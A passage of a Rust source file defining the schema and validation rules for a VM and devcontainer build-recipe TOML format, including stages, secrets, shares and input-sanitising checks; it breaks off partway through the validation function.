// Copyright 2025 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! Recipe schema — serde-derived Rust types mirroring the
//! `.ah/vm-recipe.toml` format defined in
//! [`specs/Public/Project-VM-Recipes.md`](https://github.com/agent-harbor/agent-harbor/blob/main/specs/Public/Project-VM-Recipes.md).
//!
//! All structs use `#[serde(deny_unknown_fields)]` so typos in user
//! recipes surface as errors rather than being silently ignored.

use std::collections::BTreeMap;
use std::fmt;
use std::fs;
use std::path::{Component, Path, PathBuf};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

pub use ah_vm::BootstrapCarrierPolicy;

pub(crate) const STAGE_DEFINITION_IDENTITY_ENV: &str = "AH_RECIPE_STAGE_DEFINITION_SHA256";

pub(crate) fn stage_definition_identity(stage: &Stage) -> String {
    let mut hasher = Sha256::new();
    hasher.update(b"ah-recipe-stage-definition/v1\0");
    hasher
        .update(toml::to_string(stage).expect("validated recipe stages are serializable as TOML"));
    format!("{digest:x}", digest = hasher.finalize())
}

/// Errors returned by the recipe parser.
#[derive(Debug)]
pub enum RecipeError {
    /// IO error reading the recipe file.
    Io {
        /// Path that caused the error.
        path: PathBuf,
        /// Underlying error.
        source: std::io::Error,
    },

    /// TOML parse error. Wraps `toml::de::Error` which carries span info.
    Parse(toml::de::Error),

    /// Semantic validation error (e.g. duplicate stage names).
    Validation(String),
}

impl fmt::Display for RecipeError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Io { path, source } => {
                write!(formatter, "io error reading recipe at {path:?}: {source}")
            }
            // `toml::de::Error` includes useful line, column, and source
            // context in its Display output. Recipe values are untrusted, so
            // preserve that complete diagnostic while escaping every control
            // character that could alter terminal or log structure.
            Self::Parse(source) => write!(
                formatter,
                "recipe parse error: {}",
                escape_diagnostic_controls(&source.to_string())
            ),
            Self::Validation(message) => write!(
                formatter,
                "recipe validation error: {}",
                escape_diagnostic_controls(message)
            ),
        }
    }
}

impl std::error::Error for RecipeError {
    fn source(&self) -> Option<&(dyn std::error::Error + 'static)> {
        match self {
            Self::Io { source, .. } => Some(source),
            Self::Parse(source) => Some(source),
            Self::Validation(_) => None,
        }
    }
}

impl From<toml::de::Error> for RecipeError {
    fn from(source: toml::de::Error) -> Self {
        Self::Parse(source)
    }
}

fn escape_diagnostic_controls(value: &str) -> String {
    let mut escaped = String::with_capacity(value.len());
    for ch in value.chars() {
        if ch.is_control() || matches!(ch, '\u{2028}' | '\u{2029}') {
            escaped.extend(ch.escape_debug());
        } else {
            escaped.push(ch);
        }
    }
    escaped
}

/// A full project VM recipe.
///
/// Top-level container for the four blocks defined by the spec:
/// `[recipe]`, `[base]`, Layer-3 / Layer-4 stage groups, `[output]`,
/// and `[shutdown]`. The legacy top-level `[[stage]]` form remains
/// accepted for backward compatibility and is interpreted as Layer 3.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Recipe {
    /// `[recipe]` — identification block.
    pub recipe: RecipeMeta,

    /// `[base]` — parent image reference.
    pub base: BaseRef,

    /// Legacy `[[stage]]` — ordered Layer-3 build steps. New recipes
    /// should use `[[layer3.stage]]` and `[[layer4.stage]]` instead.
    #[serde(default, rename = "stage", skip_serializing_if = "Vec::is_empty")]
    pub stages: Vec<Stage>,

    /// `[layer3]` — project-image stage graph.
    #[serde(default, skip_serializing_if = "StageGroup::is_empty")]
    pub layer3: StageGroup,

    /// `[layer4]` — starting-point stage graph layered over Layer 3.
    #[serde(default, skip_serializing_if = "StageGroup::is_empty")]
    pub layer4: StageGroup,

    /// `[layer3_source]` — optional project-source provisioning boundary.
    /// Recipes that omit this block retain the historical behavior where
    /// every stage share is provisioned before the stage runs.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub layer3_source: Option<Layer3Source>,

    /// `[output]` — tagging / retention / publication.
    pub output: Output,

    /// `[shutdown]` — finalize / cleanup behaviour. Optional in TOML.
    #[serde(default)]
    pub shutdown: Shutdown,
}

/// Explicit recipe stage group for one layer of the image pipeline.
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageGroup {
    /// `[[layerN.stage]]` — ordered stages in this layer.
    #[serde(default, rename = "stage", skip_serializing_if = "Vec::is_empty")]
    pub stages: Vec<Stage>,
}

/// Provider-neutral Layer-3 project-source provisioning contract.
///
/// The contract is deliberately independent of Docker. VM and cloud planners
/// can execute the same stage graph with a normal read-only source share,
/// while OCI lowering uses the declared boundary to place dependency inputs
/// before the expensive warmup and the bounded checkout seed afterward.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Layer3Source {
    /// Provisioning strategy. New strategies must be implemented explicitly
    /// by every lowering and cache-identity path before they can parse.
    pub strategy: Layer3SourceStrategy,

    /// Tag of the read-only `host = "."` project share being provisioned.
    pub share: String,

    /// Absolute guest-local checkout destination retained in the Layer-3
    /// image. Build products are written here, never into the host checkout.
    pub destination: String,

    /// Name of the last stage that belongs to the dependency-only warmup.
    /// The bounded tracked checkout seed is provisioned immediately after it
    /// for legacy recipes, or between the explicit Layer-3 and Layer-4 groups.
    pub warmup_through: String,
}

/// Supported Layer-3 source provisioning strategies.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Layer3SourceStrategy {
    /// Copy declared dependency inputs first, run the warmup stages, then
    /// materialize a bounded self-contained Git checkout seed.
    DependencyFirst,
}

impl StageGroup {
    /// Returns true when the group declares no stages.
    pub fn is_empty(&self) -> bool {
        self.stages.is_empty()
    }
}

/// `[recipe]` identification block.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RecipeMeta {
    /// Short stable identifier; appears in cache keys and image names.
    /// Must match `^[a-z][a-z0-9-]*$`.
    pub name: String,

    /// One-line human-readable description.
    pub description: String,

    /// Template substituted with `{project}`, `{family}`, `{tag}`,
    /// `{arch}` to form the published image name.
    pub output_image_pattern: String,

    /// Optional maintainer contact list.
    #[serde(default)]
    pub maintainers: Vec<String>,
}

/// Substrate kind for the `[base]` block.
///
/// SC10: `BaseKind::Devcontainer` selects the Docker / Podman backend
/// for both build (`ah vm build`) and runtime (`ah <agent>
/// --sandbox-type devcontainer`). `BaseKind::Vm` (the default) keeps
/// the pre-SC10 behaviour of dispatching to a `VmOrchestrator` impl
/// chosen by `base.family`.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum BaseKind {
    /// VM-backed substrate (Tart, Lima, QEMU, KubeVirt). Default.
    #[default]
    Vm,
    /// Docker / Podman container. See
    /// `specs/Public/Project-VM-Recipes.md §"In-container bootstrap"`.
    Devcontainer,
}

/// `[base].flavor` — the AH Layer-2 base-image flavor a Linux project
/// image is derived from (SC27 for VM bases, SC28 for devcontainer
/// bases). macOS bases ignore the field. See
/// `specs/Public/Project-VM-Recipes.md §"[base] block"`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum BaseFlavor {
    /// Family A — `ah-linux-nixos-base` / `agent-harbor-nixos-devcontainer-base`.
    /// Requires a `linux-nixos-*` family.
    Nixos,
    /// Family B — `ah-linux-ubuntu-base` / `agent-harbor-ubuntu-devcontainer-base`.
    /// Requires a `linux-ubuntu-*` or `linux-debian-*` family.
    Ubuntu,
    /// SC11 alias (deprecated, devcontainer-only) — `agent-harbor-nix-on-ubuntu-base`.
    /// Requires a `linux-ubuntu-*` family.
    Hybrid,
}

impl std::fmt::Display for BaseFlavor {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(match self {
            BaseFlavor::Nixos => "nixos",
            BaseFlavor::Ubuntu => "ubuntu",
            BaseFlavor::Hybrid => "hybrid",
        })
    }
}
/// `[base]` parent-image reference.
#[derive(Clone, Debug, Serialize)]
pub struct BaseRef {
    /// Substrate kind. Defaults to [`BaseKind::Vm`] for backward
    /// compatibility with pre-SC10 recipes.
    #[serde(default)]
    pub kind: BaseKind,

    /// Rolling alias OR a pinned digest (`sha256:<hex>`).
    ///
    /// When `kind = BaseKind::Vm` this is a VM image alias (Tart
    /// image name, Lima alias, qcow2 path). When `kind =
    /// BaseKind::Devcontainer` this is an OCI image reference
    /// (e.g. `debian:12-slim`,
    /// `mcr.microsoft.com/devcontainers/base:ubuntu-24.04`).
    #[serde(deserialize_with = "deserialize_base_image")]
    pub image: String,

    /// OS family the recipe was authored for. Driver refuses to run a
    /// recipe against a non-matching base.
    pub family: String,

    /// Optional (SC27/SC28). For Linux bases only: which AH Layer-2 base
    /// image flavor the project image is derived from. macOS bases ignore
    /// the field. Unknown string values are rejected at parse time with
    /// the allowed set in the diagnostic; [`Recipe::validate`] additionally
    /// checks the flavor is compatible with `family`. See
    /// [`BaseRef::effective_flavor`] for the default-resolution rule.
    #[serde(default)]
    pub flavor: Option<BaseFlavor>,

    /// First-boot carrier policy for the transient VM that materializes this
    /// recipe. The default requires a valid carrier. The local-image-build
    /// exception is VM-only and must be selected explicitly by recipes whose
    /// shipped base image starts the AH bootstrap service before build stages.
    #[serde(default)]
    pub bootstrap_carrier_policy: BootstrapCarrierPolicy,

    /// Optional SSH user the VM backend should use for provisioning and
    /// lifecycle commands. This is useful for project base images that ship a
    /// pre-created automation user with passwordless sudo, such as AH's Linux
    /// `agent` base user.
    #[serde(default)]
    pub ssh_user: Option<String>,

    /// Optional vCPU count forwarded to the VM/container backend when
    /// materializing the project image. Omitted values use the backend
    /// default.
    #[serde(default)]
    pub cpus: Option<u32>,

    /// Optional guest memory size in MiB forwarded to the backend. Project
    /// recipes that prime large incremental-build caches should declare this
    /// explicitly instead of relying on small backend defaults.
    #[serde(default)]
    pub memory_mb: Option<u32>,

    /// Optional guest disk size in GiB forwarded to the backend. Omitted
    /// values use the backend default.
    #[serde(default)]
    pub disk_gb: Option<u32>,

    /// Optional minimum `ah` binary version required to execute the recipe.
    #[serde(default)]
    pub min_ah_version: Option<String>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct BaseRefWire {
    #[serde(default)]
    kind: BaseKind,
    #[serde(deserialize_with = "deserialize_base_image")]
    image: String,
    family: String,
    #[serde(default)]
    flavor: Option<BaseFlavor>,
    #[serde(default)]
    bootstrap_carrier_policy: BootstrapCarrierPolicy,
    #[serde(default)]
    ssh_user: Option<String>,
    #[serde(default)]
    cpus: Option<u32>,
    #[serde(default)]
    memory_mb: Option<u32>,
    #[serde(default)]
    disk_gb: Option<u32>,
    #[serde(default)]
    min_ah_version: Option<String>,
}

impl<'de> Deserialize<'de> for BaseRef {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        let wire = BaseRefWire::deserialize(deserializer)?;
        let base = Self {
            kind: wire.kind,
            image: wire.image,
            family: wire.family,
            flavor: wire.flavor,
            bootstrap_carrier_policy: wire.bootstrap_carrier_policy,
            ssh_user: wire.ssh_user,
            cpus: wire.cpus,
            memory_mb: wire.memory_mb,
            disk_gb: wire.disk_gb,
            min_ah_version: wire.min_ah_version,
        };
        validate_base_image(&base).map_err(serde::de::Error::custom)?;
        Ok(base)
    }
}

impl BaseRef {
    /// Resolve the effective [`BaseFlavor`] for this base, applying the
    /// spec default when the field is omitted: `nixos` when `family`
    /// starts with `linux-nixos-`, otherwise `ubuntu`. Returns `None` for
    /// non-Linux families (macOS bases ignore the field).
    pub fn effective_flavor(&self) -> Option<BaseFlavor> {
        if let Some(f) = self.flavor {
            return Some(f);
        }
        if self.family.starts_with("linux-nixos-") {
            Some(BaseFlavor::Nixos)
        } else if self.family.starts_with("linux-") {
            Some(BaseFlavor::Ubuntu)
        } else {
            None
        }
    }
}

/// A single `[[stage]]` entry.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Stage {
    /// Unique stage label.
    #[serde(deserialize_with = "deserialize_stage_name")]
    pub name: String,

    /// Path to the executable script (relative to the recipe file).
    ///
    /// For legacy stages this script is the repair/install action. For stages
    /// that declare `[stage.idempotence]`, the explicit repair action is used
    /// for execution and Dockerfile lowering while this field remains a
    /// backward-compatible script anchor.
    pub script: String,

    /// Explicit idempotence contract for retry-portable stages.
    #[serde(default, skip_serializing_if = "StageIdempotence::is_empty")]
    pub idempotence: StageIdempotence,

    /// In-VM user to run the stage as. When unset the driver applies the
    /// platform-aware default (`admin` on macOS, `agent` on Linux/Windows).
    #[serde(default)]
    pub user: Option<String>,

    /// Optional `only_if` DSL expression — see [`crate::expr`].
    #[serde(default)]
    pub only_if: Option<String>,

    /// Per-stage timeout in seconds. The default is 1800 seconds; `0`
    /// explicitly disables the execution timeout for this stage.
    #[serde(default = "default_timeout_secs")]
    pub timeout_secs: u64,

    /// Globs whose content hash feeds the per-stage cache key.
    #[serde(default)]
    pub cache_key_inputs: Vec<String>,

    /// Extra environment variables exposed to the stage script.
    #[serde(default)]
    pub env: StageEnv,

    /// Host-process secrets exposed to the stage without writing them
    /// to the recipe TOML or the final image.
    #[serde(default, rename = "secret")]
    pub secrets: Vec<StageSecret>,

    /// Host file blobs the driver scp's into a per-stage tempdir.
    #[serde(default, rename = "host_file")]
    pub host_files: Vec<StageHostFile>,

    /// Host-side directories exposed inside the VM as shares.
    #[serde(default, rename = "share")]
    pub shares: Vec<StageShare>,
}

impl Stage {
    /// Returns true when this stage declares any explicit idempotence action.
    pub fn has_explicit_idempotence(&self) -> bool {
        !self.idempotence.is_empty()
    }

    /// Returns true when the stage declares the full check / repair / verify
    /// contract required by explicit Layer-3 and Layer-4 groups.
    pub fn has_complete_idempotence_contract(&self) -> bool {
        self.idempotence.check.is_some()
            && self.idempotence.repair.is_some()
            && self.idempotence.verify.is_some()
    }

    /// Effective check script, if one is declared.
    pub fn check_script(&self) -> Option<&str> {
        self.idempotence.check.as_ref().map(|action| action.script.as_str())
    }

    /// Effective repair/install script.
    ///
    /// Legacy stages use `stage.script`; explicit idempotence contracts use
    /// `[stage.idempotence.repair].script`.
    pub fn repair_script(&self) -> &str {
        self.idempotence
            .repair
            .as_ref()
            .map(|action| action.script.as_str())
            .unwrap_or(self.script.as_str())
    }

    /// Effective verify script, if one is declared.
    pub fn verify_script(&self) -> Option<&str> {
        self.idempotence.verify.as_ref().map(|action| action.script.as_str())
    }

    /// Ordered unique script paths used by the effective idempotence contract.
    pub fn idempotence_script_paths(&self) -> Vec<&str> {
        let mut paths = Vec::new();
        for path in [
            self.check_script(),
            Some(self.repair_script()),
            self.verify_script(),
        ]
        .into_iter()
        .flatten()
        {
            if !paths.contains(&path) {
                paths.push(path);
            }
        }
        paths
    }
}

/// Stage idempotence contract.
///
/// A complete contract is `check`, `repair` (or `install` as a TOML alias),
/// and `verify`. The VM and Dockerfile lowering paths run `check`; if it fails they
/// run `repair`; then they run `verify`. Legacy stages that omit this block run
/// `stage.script` once and rely on its exit status.
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageIdempotence {
    /// Probe whether the stage is already satisfied.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub check: Option<StageAction>,

    /// Repair/install the stage when `check` reports drift.
    #[serde(default, alias = "install", skip_serializing_if = "Option::is_none")]
    pub repair: Option<StageAction>,

    /// Verify the post-condition after `check` or `repair`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub verify: Option<StageAction>,
}

impl StageIdempotence {
    /// Returns true when no idempotence actions are declared.
    pub fn is_empty(&self) -> bool {
        self.check.is_none() && self.repair.is_none() && self.verify.is_none()
    }
}

/// One idempotence action script.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageAction {
    /// Path to the action script, relative to the recipe root.
    pub script: String,
}

fn default_timeout_secs() -> u64 {
    1800
}

/// `[stage.env]` — string-string env-var map.
///
/// Wrapper around a `BTreeMap` so iteration order is deterministic (used
/// in cache-key composition).
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(transparent)]
pub struct StageEnv(pub BTreeMap<String, String>);

/// A `[[stage.secret]]` entry. Each entry must specify exactly one of
/// `host_env` or `host_file`.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageSecret {
    /// Read the secret value from this env var on the host.
    #[serde(default)]
    pub host_env: Option<String>,

    /// Read the secret value from this file on the host.
    #[serde(default)]
    pub host_file: Option<String>,

    /// The env-var name the stage script reads.
    pub expose_as: String,

    /// When `true`, a missing source is silently absent rather than
    /// aborting the build.
    #[serde(default)]
    pub optional: bool,
}

/// Controls how a `[[stage.host_file]]` contributes to the recipe image
/// cache key.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum HostFileCacheKeyMode {
    /// Hash the host file bytes. This is the default for user-authored blobs.
    #[default]
    Content,
    /// Hash only stable metadata from the recipe. Intended for generated
    /// carrier files whose semantic identity is already represented elsewhere
    /// in the recipe cache key.
    Metadata,
}

impl HostFileCacheKeyMode {
    /// Returns true for the default content-hashing mode.
    pub fn is_content(&self) -> bool {
        matches!(self, Self::Content)
    }
}

/// A `[[stage.host_file]]` entry.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageHostFile {
    /// Host source path. Supports `${ENV_VAR}` and
    /// `${ENV_VAR:-literal-fallback}` substitutions. Relative expanded paths
    /// are resolved from the recipe root.
    pub source: String,

    /// In-VM absolute destination path.
    pub dest: String,

    /// chmod octal applied to the destination after scp. Default `"0600"`.
    #[serde(default = "default_mode")]
    pub mode: String,

    /// Strip symbols/debug sections from the copied blob before it enters the
    /// VM/devcontainer transfer context. Intended for executable override
    /// blobs such as a locally built `ah` binary where debug symbols would
    /// otherwise dominate Docker build contexts.
    #[serde(default)]
    pub strip: bool,

    /// How this host file participates in recipe cache-key composition.
    /// Defaults to hashing the host file bytes.
    #[serde(default, skip_serializing_if = "HostFileCacheKeyMode::is_content")]
    pub cache_key: HostFileCacheKeyMode,

    /// When `true`, an unset required environment variable or a genuinely
    /// absent resolved path is omitted. Malformed interpolation, non-regular
    /// files, and unreadable files still abort the build. Mirrors the
    /// `[[stage.secret]].optional` intent for blob inputs (e.g. an Apple
    /// `.p12` cert that may not exist on a contributor's machine).
    #[serde(default)]
    pub optional: bool,
}

fn default_mode() -> String {
    "0600".to_string()
}

/// A `[[stage.share]]` entry.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StageShare {
    /// Host path (relative to the recipe file).
    pub host: String,

    /// Mount tag inside the VM.
    pub tag: String,

    /// Access mode (`ro` | `rw`).
    pub mode: String,
}

/// `[output]` block.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Output {
    /// Tags applied to the finalized image.
    pub tags: Vec<String>,

    /// Non-secret environment variables persisted into the finalized
    /// devcontainer image. Stage-local values belong in `[stage.env]`;
    /// secrets must use `[[stage.secret]]` or runtime injection instead.
    #[serde(default)]
    pub env: StageEnv,

    /// Optional retention policy.
    #[serde(default)]
    pub retention: Option<Retention>,

    /// Optional list of cloud destinations to push to.
    #[serde(default, rename = "publish")]
    pub publish: Vec<OutputPublish>,

    /// When `true`, the driver also produces a `-running` variant by
    /// suspending the just-finalized image (Tart only).
    #[serde(default)]
    pub produce_running_variant: bool,
}

/// `[output].retention` policy.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Retention {
    /// Keep the N most-recently-built revisions.
    #[serde(default)]
    pub keep_count: Option<usize>,

    /// Keep anything built within this duration (e.g. `"30d"`).
    #[serde(default)]
    pub keep_for: Option<String>,
}

/// A `[[output.publish]]` entry.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct OutputPublish {
    /// Published image name (registry + repo).
    pub destination: String,

    /// Publishing channel (e.g. `"stable"`, `"nightly"`).
    pub channel: String,

    /// Target architecture for this entry.
    #[serde(default)]
    pub arch: Option<String>,
}

/// `[shutdown]` block.
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Shutdown {
    /// How long to wait for a graceful ACPI shutdown before force-killing.
    #[serde(default = "default_graceful_secs")]
    pub graceful_timeout_secs: u64,

    /// Optional finalize script that runs just before shutdown.
    #[serde(default)]
    pub finalize_script: Option<String>,

    /// Optional override for the user under which `finalize_script` runs.
    #[serde(default)]
    pub finalize_user: Option<String>,
}

fn default_graceful_secs() -> u64 {
    60
}

impl Default for Shutdown {
    fn default() -> Self {
        Self {
            graceful_timeout_secs: default_graceful_secs(),
            finalize_script: None,
            finalize_user: None,
        }
    }
}

// ---------------------------------------------------------------------------
// Constructors + validation
// ---------------------------------------------------------------------------

impl Recipe {
    /// Parse a recipe from a TOML string.
    #[allow(clippy::should_implement_trait)]
    pub fn from_str(toml_str: &str) -> Result<Self, RecipeError> {
        let recipe: Recipe = toml::from_str(toml_str)?;
        recipe.validate()?;
        Ok(recipe)
    }

    /// Parse a recipe from a TOML file at `path`.
    pub fn from_file<P: AsRef<Path>>(path: P) -> Result<Self, RecipeError> {
        let path = path.as_ref();
        let bytes = fs::read_to_string(path).map_err(|e| RecipeError::Io {
            path: path.to_path_buf(),
            source: e,
        })?;
        Self::from_str(&bytes)
    }

    /// True when the recipe uses explicit Layer-3 / Layer-4 stage groups.
    pub fn has_explicit_stage_groups(&self) -> bool {
        !self.layer3.is_empty() || !self.layer4.is_empty()
    }

    /// Layer-3 project-image stages.
    ///
    /// Legacy `[[stage]]` recipes are treated as Layer 3 so existing recipe
    /// files and in-memory callers remain compatible.
    pub fn layer3_stages(&self) -> &[Stage] {
        if self.has_explicit_stage_groups() {
            &self.layer3.stages
        } else {
            &self.stages
        }
    }

    /// Layer-4 starting-point stages.
    pub fn layer4_stages(&self) -> &[Stage] {
        &self.layer4.stages
    }

    /// Index of the final dependency-only warmup stage when
    /// `[layer3_source]` is enabled.
    ///
    /// [`Recipe::validate`] guarantees that a configured stage exists, so a
    /// missing index here can only arise from an unvalidated in-memory recipe.
    pub fn layer3_source_warmup_index(&self) -> Option<usize> {
        let source = self.layer3_source.as_ref()?;
        self.layer3_stages()
            .iter()
            .position(|stage| stage.name == source.warmup_through)
    }

    /// True when Layer 3 ends at the dependency warmup boundary.
    ///
    /// Such a recipe publishes a dependency-addressed artifact before the
    /// bounded checkout and Layer-4 finalization are materialized.
    pub fn has_dependency_only_layer3(&self) -> bool {
        self.has_explicit_stage_groups()
            && self
                .layer3_source_warmup_index()
                .is_some_and(|index| index + 1 == self.layer3_stages().len())
    }

    /// Provider-neutral stage graph in execution order: Layer 3, then Layer 4.
    pub fn execution_stages(&self) -> Vec<&Stage> {
        self.layer3_stages().iter().chain(self.layer4_stages()).collect()
    }

    /// Validate a recipe for cross-OS execution where host source cannot be
    /// mounted in-place with write-through semantics.
    ///
    /// Read-only source carriers and explicit delta/host-file inputs remain
    /// portable. Writable `[[stage.share]]` mounts are rejected because they
    /// depend on direct writes into the host checkout.
    pub fn validate_cross_os_portability(&self) -> Result<(), RecipeError> {
        self.validate()?;
        for stage in self.execution_stages() {
            for share in &stage.shares {
                if share.mode == "rw" {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': cross-OS execution rejects writable host-source share \
                         tag='{}' host='{}'; use a read-only source carrier plus an explicit \
                         guest-local build directory or workspace delta",
                        stage.name, share.tag, share.host
                    )));
                }
            }
        }
        Ok(())
    }

    /// Apply semantic validation:
    ///
    /// - `recipe.name` matches `^[a-z][a-z0-9-]*$`.
    /// - Stage names are unique.
    /// - Each `[[stage.secret]]` specifies exactly one of `host_env`
    ///   or `host_file`.
    pub fn validate(&self) -> Result<(), RecipeError> {
        // Name pattern.
        let name = &self.recipe.name;
        if name.is_empty() || !name.chars().next().unwrap().is_ascii_lowercase() {
            return Err(RecipeError::Validation(format!(
                "recipe.name '{name}' must start with a lowercase ASCII letter"
            )));
        }
        for ch in name.chars() {
            if !(ch.is_ascii_lowercase() || ch.is_ascii_digit() || ch == '-') {
                return Err(RecipeError::Validation(format!(
                    "recipe.name '{name}' contains invalid character {ch:?}; \
                     must match ^[a-z][a-z0-9-]*$"
                )));
            }
        }

        validate_base_image(&self.base)?;
        if self.base.kind == BaseKind::Devcontainer
            && self.base.bootstrap_carrier_policy != BootstrapCarrierPolicy::Required
        {
            return Err(RecipeError::Validation(
                "[base].bootstrap_carrier_policy is VM-only; devcontainer startup uses its runtime enrollment carrier"
                    .to_string(),
            ));
        }
        validate_base_flavor(&self.base)?;
        validate_base_resources(&self.base)?;

        if !self.stages.is_empty() && self.has_explicit_stage_groups() {
            return Err(RecipeError::Validation(
                "recipe cannot mix legacy top-level [[stage]] entries with explicit \
                 [[layer3.stage]] / [[layer4.stage]] groups"
                    .to_string(),
            ));
        }

        validate_layer3_source(self)?;

        // Stage names unique.
        let mut seen = std::collections::HashSet::new();
        for (layer_name, stage) in self.validation_stage_entries() {
            if !is_valid_stage_name(&stage.name) {
                return Err(RecipeError::Validation(format!(
                    "stage name {:?} must be 1 to 64 ASCII characters drawn from \
                     [A-Za-z0-9._-], and must not be '.' or '..'",
                    stage.name
                )));
            }

            if !seen.insert(stage.name.as_str()) {
                return Err(RecipeError::Validation(format!(
                    "stage name '{}' is not unique within the recipe stage graph",
                    stage.name
                )));
            }

            if stage.has_explicit_idempotence() && !stage.has_complete_idempotence_contract() {
                return Err(RecipeError::Validation(format!(
                    "stage '{}': [stage.idempotence] must declare check, repair/install, and verify actions",
                    stage.name
                )));
            }
            if matches!(layer_name, "layer3" | "layer4")
                && !stage.has_complete_idempotence_contract()
            {
                return Err(RecipeError::Validation(format!(
                    "stage '{}': [[{}.stage]] requires an explicit idempotence contract with check, repair/install, and verify actions",
                    stage.name, layer_name
                )));
            }

            validate_recipe_relative_path(
                &format!("stage '{}': script", stage.name),
                &stage.script,
                false,
            )?;
            for (phase, script) in [
                ("check", stage.check_script()),
                ("repair", Some(stage.repair_script())),
                ("verify", stage.verify_script()),
            ]
            .into_iter()
            .filter_map(|(phase, script)| script.map(|script| (phase, script)))
            {
                validate_recipe_relative_path(
                    &format!("stage '{}': idempotence.{phase}.script", stage.name),
                    script,
                    false,
                )?;
            }

            for input in &stage.cache_key_inputs {
                validate_recipe_relative_path(
                    &format!("stage '{}': cache_key_inputs", stage.name),
                    input,
                    false,
                )?;
            }

            for share in &stage.shares {
                validate_recipe_relative_path(
                    &format!("stage '{}': [[stage.share]].host", stage.name),
                    &share.host,
                    true,
                )?;
            }

            // Stage env keys render into shell variable assignments
            // in the Docker dispatch path; keep them to portable
            // POSIX-style identifiers.
            for key in stage.env.0.keys() {
                if !is_valid_env_name(key) {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': [stage.env] key '{}' must match ^[A-Za-z_][A-Za-z0-9_]*$",
                        stage.name, key
                    )));
                }
            }

            // SECURITY: stage.user is interpolated into Dockerfile USER /
            // COPY --chown directives and into the docker exec user flag
            // for the VM dispatch path. Reject anything that could break
            // out of those single-line directives or smuggle shell
            // metacharacters into the build (newlines, CR, NUL, quote
            // characters, backslash, '$', backtick, etc.). The portable
            // POSIX/Docker shape is `name[:name]` or numeric UID[:GID],
            // limited to a conservative ASCII set.
            if let Some(user) = stage.user.as_deref() {
                if !is_valid_stage_user(user) {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': user = '{}' must be a single-line user[:group] (or numeric UID[:GID]) drawn from [A-Za-z0-9._-] — control characters, whitespace and shell metacharacters are rejected",
                        stage.name, user
                    )));
                }
            }

            // SECURITY: share.tag is interpolated into `WORKDIR /mnt/{tag}`
            // and `COPY ... /mnt/{tag}` Dockerfile directives and into
            // mount-namespace guest paths. A tag containing newlines,
            // path separators, or whitespace can inject Dockerfile
            // directives or escape the intended /mnt/ subtree. Restrict
            // to a portable virtio-9p / shared-folder tag shape.
            for share in &stage.shares {
                if !is_valid_share_tag(&share.tag) {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': [[stage.share]].tag = '{}' must be a single-line identifier drawn from [A-Za-z0-9._-] — '/', whitespace, control characters and shell metacharacters are rejected",
                        stage.name, share.tag
                    )));
                }
                if !matches!(share.mode.as_str(), "ro" | "rw") {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': [[stage.share]].mode = '{}' must be 'ro' or 'rw'",
                        stage.name, share.mode
                    )));
                }
                if self.base.kind == BaseKind::Devcontainer && share.mode != "ro" {
                    return Err(RecipeError::Validation(format!(
                        "stage '{}': devcontainer [[stage.share]].mode must be 'ro'; \
                         devcontainer builds copy read-only source into an image-local \
                         workspace, and host-write-through requires an explicit in-place \
                         workspace mode",
                        stage.name
                    )));
                }
            }

            // Secret source exclusivity.
            for secret in &stage.secrets {
                match (&secret.host_env, &secret.host_file) {
                    (None, None) => {
                        return Err(RecipeError::Validation(format!(
                            "stage '{}': [[stage.secret]] expose_as='{}' \
                             must specify exactly one of host_env / host_file",
                            stage.name, secret.expose_as
                        )));
                    }
                    (Some(_), Some(_)) => {
                        return Err(RecipeError::Validation(format!(
                            "stage '{}': [[stage.secret]] expose_as='{}' \
                             must specify exactly one of host_env / host_file, not both",
                            stage.name, secret.expose_as
                        )));
                    }
                    _ => {}
                }
            }

            // host_file dest must be under a permitted tmp / home prefix.
            for hf in &stage.host_files {
                let dest = hf.dest.as_str();
                if !is_permitted_host_file_dest(dest) {
                    return Err(RecipeError::Validation(format!(
